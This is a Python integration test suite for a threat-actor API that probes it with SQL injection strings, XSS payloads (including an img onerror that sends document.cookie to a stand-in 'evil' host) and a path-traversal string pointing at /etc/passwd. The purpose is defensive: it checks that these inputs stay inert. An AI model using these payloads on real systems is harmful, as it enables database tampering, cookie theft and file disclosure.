"""P7-01 API-boundary security probes — integration tier.

Three claims this suite pins down permanently:
1. Injection payloads through search/filter parameters are DATA, never code: parameterised
   queries mean a 200 with filtered results and an intact table, not a 500 or data loss.
2. Script payloads round-trip verbatim as JSON strings — the API performs no HTML processing;
   escaping is the renderer's job (React by default) and must never be "fixed" server-side.
3. Every response carries baseline security headers, including error responses — a 404 page
   rendered in a browser frame is still an attack surface.

Plus one meta-test proving the authz manifest gate actually fires on undeclared routes.
"""

from __future__ import annotations

import json
from collections.abc import Iterator
from pathlib import Path

import pytest
from asgi_lifespan import LifespanManager
from db_utils import dsn, env_file_value, fresh_database, seed_users
from httpx import ASGITransport, AsyncClient

pytestmark = pytest.mark.integration

TEST_DB = "threatactors_secprobes"
BACKEND_ROOT = Path(__file__).resolve().parents[1]
MANIFEST_PATH = BACKEND_ROOT / "tests" / "authz_manifest.json"

USERS: list[tuple[str, str, str, str]] = [
    ("secprobes-admin@acme.example", "SecProbes-Admin-Pw1!", "admin", "GREEN"),
    ("secprobes-analyst@acme.example", "SecProbes-Analyst-Pw1!", "analyst", "AMBER"),
]


@pytest.fixture(scope="module")
def sec_db() -> Iterator[str]:
    yield from fresh_database(TEST_DB, seed=lambda d: seed_users(d, USERS))


@pytest.fixture(autouse=True)
def _sec_env(monkeypatch: pytest.MonkeyPatch, sec_db: str) -> None:
    monkeypatch.setenv("DATABASE_URL", dsn(sec_db))
    monkeypatch.setenv(
        "REDIS_URL",
        f"redis://:{env_file_value('REDIS_PASSWORD')}@127.0.0.1:{env_file_value('REDIS_PORT')}/19",
    )


@pytest.fixture
async def app():  # type: ignore[no-untyped-def]
    from app.main import create_app

    application = create_app()
    async with LifespanManager(application):
        yield application


def _client(app):  # type: ignore[no-untyped-def]
    return AsyncClient(transport=ASGITransport(app=app), base_url="http://sec.test")


def _csrf(cookies: dict[str, str]) -> dict[str, str]:
    return {"X-CSRF-Token": cookies["csrf_token"]}


async def _login(ac: AsyncClient) -> dict[str, str]:  # type: ignore[no-untyped-def]
    resp = await ac.post(
        "/api/v1/auth/login",
        json={"email": "secprobes-analyst@acme.example", "password": "SecProbes-Analyst-Pw1!"},
    )
    assert resp.status_code == 200, resp.text
    cookies: dict[str, str] = {}
    for raw in resp.headers.get_list("set-cookie"):
        name_value = raw.split(";")[0]
        if "=" in name_value:
            k, v = name_value.split("=", 1)
            cookies[k.strip()] = v.strip()
    return cookies


SQL_PAYLOADS = [
    "' OR 1=1 --",
    "'; DROP TABLE threat_actor;--",
    "1 UNION SELECT username, password_hash FROM users--",
    "%25' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
]


async def test_sql_meta_payloads_filter_without_breaking(app) -> None:  # type: ignore[no-untyped-def]
    """Payloads must come back as empty/filtered results — and the table must survive them."""
    async with _client(app) as ac:
        cookies = await _login(ac)
        created = await ac.post(
            "/api/v1/actors", cookies=cookies, headers=_csrf(cookies),
            json={"name": "Probe Sentinel Actor"},
        )
        assert created.status_code == 201, created.text

        for payload in SQL_PAYLOADS:
            r = await ac.get("/api/v1/actors", params={"q": payload}, cookies=cookies)
            assert r.status_code == 200, f"{payload!r}: {r.status_code} {r.text[:200]}"
            # No data leak: every payload is literal search text, so nothing matches.
            names = [a["name"] for a in r.json()["items"]]
            assert "Probe Sentinel Actor" not in names, f"{payload!r} matched rows — injection?!"

        # Integrity after the storm: sentinel still readable via normal search.
        ok = await ac.get("/api/v1/actors", params={"q": "Sentinel"}, cookies=cookies)
        assert ok.status_code == 200
        assert any(a["name"] == "Probe Sentinel Actor" for a in ok.json()["items"])


XSS_PAYLOADS = [
    "<script>alert('xss')</script>",
    '<img src=x onerror="fetch(\'//evil/\'+document.cookie)">',
    "javascript:alert(1)",
]


async def test_script_payloads_round_trip_verbatim_as_json(app) -> None:  # type: ignore[no-untyped-def]
    """The API is a JSON boundary: payloads must be stored/returned as inert strings, never
    stripped (analyst needs the literal IOC text) and never HTML-processed."""
    async with _client(app) as ac:
        cookies = await _login(ac)
        for i, payload in enumerate(XSS_PAYLOADS):
            created = await ac.post(
                "/api/v1/actors", cookies=cookies, headers=_csrf(cookies),
                json={"name": f"{payload} #{i}"},
            )
            assert created.status_code == 201, created.text
            got = await ac.get(f"/api/v1/actors/{created.json()['id']}", cookies=cookies)
            assert got.status_code == 200
            # Verbatim — byte-for-byte string equality through store+read.
            assert got.json()["name"] == f"{payload} #{i}"


async def test_malformed_ids_and_traversal_never_produce_5xx(app) -> None:  # type: ignore[no-untyped-def]
    async with _client(app) as ac:
        cookies = await _login(ac)
        nasty = [
            "../../etc/passwd", "%2e%2e%2f", "00000000-0000-0000-0000-000000000000x", "<script>",
        ]
        for value in nasty:
            r = await ac.get(f"/api/v1/actors/{value}", cookies=cookies)
            # Any client-side outcome is fine; the boundary must never expose a server error.
            assert r.status_code < 500, f"{value!r} → {r.status_code}"


async def test_baseline_security_headers_on_success_and_error(app) -> None:  # type: ignore[no-untyped-def]
    """nosniff stops MIME confusion; DENY stops framing of any API response; no-referrer
    keeps internal URLs out of third-party logs. Must hold on errors too."""
    async with _client(app) as ac:
        for url in ("/api/v1/healthz", "/api/v1/actors/nonexistent-path"):
            r = await ac.get(url)
            # Any status the boundary legitimately returns — auth-rejected included — carries them.
            assert r.status_code < 500
            h = {k.lower(): v for k, v in r.headers.items()}
            assert h.get("x-content-type-options") == "nosniff", url
            assert h.get("x-frame-options") == "DENY", url
            assert h.get("referrer-policy") == "no-referrer", url


def _openapi_routes(app) -> set[str]:  # type: ignore[no-untyped-def]
    routes = set()
    for path, ops in app.openapi()["paths"].items():
        for method in ops:
            if method.upper() in {"GET", "POST", "PUT", "PATCH", "DELETE"}:
                routes.add(f"{method.upper()} {path}")
    return routes


def test_authz_gate_fires_on_undeclared_route(app) -> None:  # type: ignore[no-untyped-def]
    """Meta-test for the authz manifest gate itself: a route added without a manifest entry
    MUST appear as undeclared — otherwise every future endpoint is silently unauthorised."""
    declared = set(json.loads(MANIFEST_PATH.read_text()))

    @app.get("/api/v1/__synthetic_guard_probe__")  # in-process only; nothing persists
    def _probe() -> dict[str, bool]:
        return {"ok": True}

    app.openapi_schema = None  # force schema regeneration to include the synthetic route
    routes = _openapi_routes(app)
    assert "GET /api/v1/__synthetic_guard_probe__" in routes - declared
